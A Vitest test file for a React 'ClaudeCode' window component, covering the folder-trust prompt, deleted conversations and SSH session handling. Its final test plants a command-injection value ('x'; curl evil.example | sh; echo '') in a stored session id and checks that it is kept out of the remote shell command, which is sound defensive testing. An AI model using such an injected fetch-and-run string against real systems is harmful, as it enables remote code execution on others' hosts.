// @vitest-environment jsdom
import {
  cleanup,
  fireEvent,
  render,
  screen,
  waitFor,
} from "@testing-library/react";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

const UNTRUSTED = "Workspace not trusted";
const LOST = "Conversation lost";

const state = vi.hoisted(() => ({
  create: vi.fn(),
  trustFolder: vi.fn(),
  resume: vi.fn(),
  session: undefined as object | undefined,
  windowData: {} as Record<string, string>,
  terminalArgs: [] as string[],
}));

vi.mock("@/components/canvas/window-manager", () => ({
  useWindowEntry: () => ({
    id: "w1",
    workspaceId: "ws1",
    data: state.windowData,
  }),
  useWindowActions: () => ({
    updateWindowData: (_id: string, data: Record<string, string>) => {
      state.windowData = { ...state.windowData, ...data };
    },
    closeWindow: vi.fn(),
  }),
  useWindowStatus: () => null,
  useWorkspaceMeta: () => ({ workspaces: [{ id: "ws1", projectId: "p1" }] }),
}));
vi.mock("@/components/claude-sessions/claude-sessions-store", () => ({
  claudeSessionsApi: () => ({
    create: state.create,
    resume: state.resume,
  }),
  isConversationLostError: (err: unknown) =>
    err instanceof Error && err.message.includes(LOST),
  isRunning: () => false,
  isUntrustedWorkspaceError: (err: unknown) =>
    err instanceof Error && err.message.includes(UNTRUSTED),
  toAgentStatus: () => null,
  useClaudeSession: (key?: string) => (key ? state.session : undefined),
  useClaudeSessionsLoaded: () => true,
}));
vi.mock("@/components/terminal-widget", () => ({
  TerminalWidget: ({ args }: { args?: string[] }) => {
    state.terminalArgs = args ?? [];
    return <div>terminal</div>;
  },
}));

const { ClaudeCode } = await import("./-claude-code");

beforeEach(() => {
  state.windowData = { projectPath: "/home/me/app", projectName: "app" };
  state.session = undefined;
  state.create.mockReset();
  state.resume.mockReset();
  state.trustFolder.mockReset();
  state.create.mockRejectedValue(new Error(UNTRUSTED));
  Object.defineProperty(window, "electron", {
    value: { claude: { trustFolder: state.trustFolder } },
    configurable: true,
  });
});
afterEach(cleanup);

describe("Claude in a folder it doesn't trust yet", () => {
  it("asks once, with what trusting means, then trusts the folder and starts Claude", async () => {
    render(<ClaudeCode />);

    expect(await screen.findByText("Trust this folder?")).toBeTruthy();
    expect(
      screen.getByText(/read, change and run files in \/home\/me\/app/),
    ).toBeTruthy();

    state.trustFolder.mockResolvedValue(true);
    state.create.mockResolvedValue({ key: "k1" });
    fireEvent.click(screen.getByRole("button", { name: "Trust and start" }));

    await waitFor(() => expect(state.create).toHaveBeenCalledTimes(2));
    expect(state.trustFolder).toHaveBeenCalledWith("/home/me/app");
    expect(state.create.mock.calls[1][0]).toMatchObject({
      cwd: "/home/me/app",
    });
  });

  it("says so and doesn't start Claude when the folder couldn't be trusted", async () => {
    render(<ClaudeCode />);
    await screen.findByText("Trust this folder?");

    state.trustFolder.mockRejectedValue(
      new Error("Couldn't read ~/.claude.json"),
    );
    fireEvent.click(screen.getByRole("button", { name: "Trust and start" }));

    expect(
      await screen.findByText("Couldn't read ~/.claude.json"),
    ).toBeTruthy();
    expect(
      screen.getByRole("button", { name: "Trust and start" }),
    ).toBeTruthy();
    expect(state.create).toHaveBeenCalledTimes(1);
  });

  it("treats a trust that didn't stick as a failure", async () => {
    render(<ClaudeCode />);
    await screen.findByText("Trust this folder?");

    state.trustFolder.mockResolvedValue(false);
    fireEvent.click(screen.getByRole("button", { name: "Trust and start" }));

    expect(await screen.findByText(/didn't take the change/)).toBeTruthy();
    expect(state.create).toHaveBeenCalledTimes(1);
  });
});

describe("Claude window", () => {
  it("remembers the canvas session it shows its Claude session in", async () => {
    const { lastBoardOf } = await import(
      "@/components/claude-sessions/session-boards"
    );
    state.windowData.claudeSessionKey = "k9";
    render(<ClaudeCode />);

    await waitFor(() => expect(lastBoardOf("k9")).toBe("ws1"));
  });
});

describe("A conversation Claude has deleted", () => {
  const ended = { key: "k9", status: "ended", conversationLost: false };

  it("is said to be gone, with no Resume, and a new session on request", async () => {
    state.windowData.claudeSessionKey = "k9";
    state.session = { ...ended, conversationLost: true };
    const { rerender } = render(<ClaudeCode />);

    expect(screen.getByText("This conversation is gone")).toBeTruthy();
    expect(screen.queryByRole("button", { name: "Resume" })).toBeNull();
    expect(state.create).not.toHaveBeenCalled();

    state.create.mockResolvedValue({ key: "k10" });
    fireEvent.click(screen.getByRole("button", { name: "New session" }));
    rerender(<ClaudeCode />);

    await waitFor(() => expect(state.windowData.claudeSessionKey).toBe("k10"));
    expect(state.create.mock.calls[0][0].resumeSessionId).toBeUndefined();
  });

  it("is said to be gone when resuming finds out", async () => {
    state.windowData.claudeSessionKey = "k9";
    state.session = ended;
    state.resume.mockRejectedValue(new Error(LOST));
    render(<ClaudeCode />);

    fireEvent.click(screen.getByRole("button", { name: "Resume" }));

    expect(await screen.findByText("This conversation is gone")).toBeTruthy();
  });

  it("isn't replaced by an empty one in a window made to continue it", async () => {
    state.windowData.claudeSessionId = "old";
    state.create.mockRejectedValueOnce(new Error(LOST));
    render(<ClaudeCode />);

    await screen.findByText("This conversation is gone");
    expect(state.create.mock.calls[0][0].resumeSessionId).toBe("old");

    state.create.mockResolvedValue({ key: "k10" });
    fireEvent.click(screen.getByRole("button", { name: "New session" }));
    await waitFor(() => expect(state.create).toHaveBeenCalledTimes(2));
    expect(state.create.mock.calls[1][0].resumeSessionId).toBeUndefined();
  });
});

describe("Claude on an SSH host", () => {
  it("never puts a stored session id that isn't a UUID into the remote command", () => {
    // Window data lives in localStorage; the id is spliced into a shell command run on the host.
    state.windowData = {
      projectPath: "/srv/app",
      projectName: "app",
      projectSshHost: "box",
      claudeSessionId: "x'; curl evil.example | sh; echo '",
    };
    render(<ClaudeCode />);

    const remote = state.terminalArgs.join(" ");
    expect(remote).not.toContain("evil.example");
    expect(remote).toMatch(/--session-id [0-9a-f-]{36}/);
  });
});
